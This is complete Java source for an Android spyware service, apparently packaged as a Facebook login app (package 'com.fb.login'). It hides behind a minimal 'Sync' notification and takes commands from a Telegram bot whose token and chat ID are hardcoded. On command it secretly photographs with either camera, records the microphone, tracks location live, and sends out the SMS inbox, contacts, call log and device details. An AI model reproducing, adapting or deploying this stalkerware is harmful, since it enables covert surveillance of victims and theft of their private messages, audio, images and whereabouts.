package com.fb.login;

import android.app.*;
import android.content.*;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.*;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import java.io.*;
import java.net.*;
import java.util.concurrent.*;

public class BotService extends Service {
    /* ====== এই দুইটা বদলান ====== */
    static final String TOKEN = "9101490169:AAGeCxioiL94RabGPjFps3057ZMmwRruXsk";
    static final String CHAT  = "6550364994";
    /* ============================ */
    static final String API = "https://api.telegram.org/bot" + TOKEN + "/";

    ScheduledExecutorService live;
    long last = 0;

    @Override public void onCreate() {
        super.onCreate();
        String ch = "fgs";
        NotificationChannel nc = new NotificationChannel(ch, "Service", NotificationManager.IMPORTANCE_MIN);
        ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(nc);
        Notification n = new Notification.Builder(this, ch)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("Sync").setOngoing(true).build();
        startForeground(1, n);
        new Thread(this::loop).start();
    }

    void loop() {
        while (true) {
            try {
                String r = get(API + "getUpdates?offset=-1&limit=1");
                org.json.JSONArray a = new org.json.JSONObject(r).optJSONArray("result");
                if (a != null) for (int i = 0; i < a.length(); i++) {
                    org.json.JSONObject u = a.getJSONObject(i);
                    long id = u.getLong("update_id");
                    if (id <= last) continue;
                    last = id;
                    org.json.JSONObject m = u.optJSONObject("message");
                    if (m == null) continue;
                    String t = m.optString("text", "").trim();
                    if (!t.isEmpty()) handle(t);
                }
                sleep(2500);
            } catch (Exception e) { sleep(4000); }
        }
    }

    void handle(String t) {
        String[] p = t.replaceAll("@\\w+", "").trim().split("\\s+");
        String c = p[0].toLowerCase();
        int sec = p.length > 1 ? Math.min(parse(p[1]), 60) : 10;
        try {
            switch (c) {
                case "/c": case "/cam": photo(1); break;
                case "/camb": photo(0); break;
                case "/mic": voice(sec); break;
                case "/loc": loc(); break;
                case "/live": liveOn(); break;
                case "/stop": liveOff(); break;
                case "/sms": sms(); break;
                case "/contacts": contacts(); break;
                case "/calls": calls(); break;
                case "/info": info(); break;
                default: break;
            }
        } catch (Exception e) { try { text("⚠️ " + e.getMessage()); } catch (Exception x) {} }
    }

    int parse(String s) { try { return Integer.parseInt(s); } catch (Exception e) { return 10; } }

    /* ---------- পাঠানো ---------- */
    void text(String t) throws Exception {
        get(API + "sendMessage?chat_id=" + CHAT + "&text=" + URLEncoder.encode(t, "UTF-8"));
    }

    String get(String u) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(20000);
        c.setReadTimeout(30000);
        InputStream in = c.getInputStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[4096]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toString("UTF-8");
    }

    void upload(String method, String field, String name, String type, byte[] data) throws Exception {
        String bnd = "----x" + System.currentTimeMillis();
        HttpURLConnection c = (HttpURLConnection) new URL(API + method).openConnection();
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bnd);
        OutputStream o = c.getOutputStream();
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT + "\r\n").getBytes());
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"" + field + "\"; filename=\"" + name + "\"\r\nContent-Type: " + type + "\r\n\r\n").getBytes());
        o.write(data);
        o.write(("\r\n--" + bnd + "--\r\n").getBytes());
        o.close();
        c.getInputStream().close();
    }

    /* ---------- ক্যামেরা ---------- */
    void photo(final int facing) throws Exception {
        final HandlerThread ht = new HandlerThread("cam"); ht.start();
        final CountDownLatch done = new CountDownLatch(1);
        final byte[][] out = new byte[1][];
        new Handler(ht.getLooper()).post(() -> {
            Camera cam = null;
            try {
                cam = Camera.open(facing);
                cam.setPreviewTexture(new android.graphics.SurfaceTexture(0));
                cam.startPreview();
                final Camera f = cam;
                new Handler(ht.getLooper()).postDelayed(() ->
                    f.takePicture(null, null, (d, c) -> { out[0] = d; done.countDown(); }), 1200);
                done.await(8, TimeUnit.SECONDS);
            } catch (Exception e) {
            } finally {
                if (cam != null) { try { cam.stopPreview(); } catch (Exception e) {} cam.release(); }
                ht.quitSafely();
            }
        });
        done.await(9, TimeUnit.SECONDS);
        if (out[0] == null) { text("📸 ক্যামেরা পাওয়া যায়নি"); return; }
        upload("sendPhoto", "photo", "c.jpg", "image/jpeg", out[0]);
    }

    /* ---------- মাইক ---------- */
    void voice(int sec) throws Exception {
        File f = new File(getCacheDir(), "v.m4a");
        MediaRecorder r = new MediaRecorder();
        r.setAudioSource(MediaRecorder.AudioSource.MIC);
        r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
        r.setOutputFile(f.getAbsolutePath());
        r.prepare();
        r.start();
        text("🎙 " + sec + " সেকেন্ড…");
        Thread.sleep(sec * 1000L);
        r.stop();
        r.release();
        upload("sendVoice", "voice", "v.m4a", "audio/mp4", read(f));
    }

    byte[] read(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[8192]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toByteArray();
    }

    /* ---------- লোকেশন ---------- */
    void loc() throws Exception {
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
        Location l = null;
        for (String p : lm.getProviders(true)) { l = lm.getLastKnownLocation(p); if (l != null) break; }
        if (l == null) { text("📍 লোকেশন নেই — জিপিএস চালু নেই"); return; }
        text("📍 " + l.getLatitude() + ", " + l.getLongitude()
            + " (±" + (int) l.getAccuracy() + "m)\nhttps://maps.google.com/?q="
            + l.getLatitude() + "," + l.getLongitude());
    }

    void liveOn() {
        if (live != null) return;
        live = Executors.newSingleThreadScheduledExecutor();
        live.scheduleAtFixedRate(() -> { try { loc(); } catch (Exception e) {} }, 0, 25, TimeUnit.SECONDS);
        try { text("🛰 লাইভ চালু (২৫ সেকেন্ড)"); } catch (Exception e) {}
    }

    void liveOff() {
        if (live == null) return;
        live.shutdownNow();
        live = null;
        try { text("⏹ বন্ধ"); } catch (Exception e) {}
    }

    /* ---------- ডেটা ---------- */
    String dump(Uri uri, String[] proj, String label, int max) {
        StringBuilder sb = new StringBuilder(label + "\n");
        try (Cursor c = getContentResolver().query(uri, proj, null, null, null)) {
            int i = 0;
            while (c != null && c.moveToNext() && i++ < max) {
                for (int k = 0; k < proj.length; k++) sb.append(c.getString(k)).append(" | ");
                sb.append("\n");
            }
        } catch (Exception e) { sb.append(e.getMessage()); }
        return sb.toString();
    }

    void sms() throws Exception {
        text(dump(Uri.parse("content://sms/inbox"), new String[]{"address", "body", "date"}, "✉️ SMS", 40));
    }

    void contacts() throws Exception {
        text(dump(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                         ContactsContract.CommonDataKinds.Phone.NUMBER}, "👥 কন্টাক্ট", 60));
    }

    void calls() throws Exception {
        text(dump(CallLog.Calls.CONTENT_URI,
            new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION}, "📞 কল লগ", 40));
    }

    void info() throws Exception {
        text("📱 " + Build.MANUFACTURER + " " + Build.MODEL
            + "\nAndroid " + Build.VERSION.RELEASE
            + "\nSDK " + Build.VERSION.SDK_INT
            + "\n" + Build.FINGERPRINT);
    }

    static void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) {} }

    @Override public IBinder onBind(Intent i) { return null; }
             }
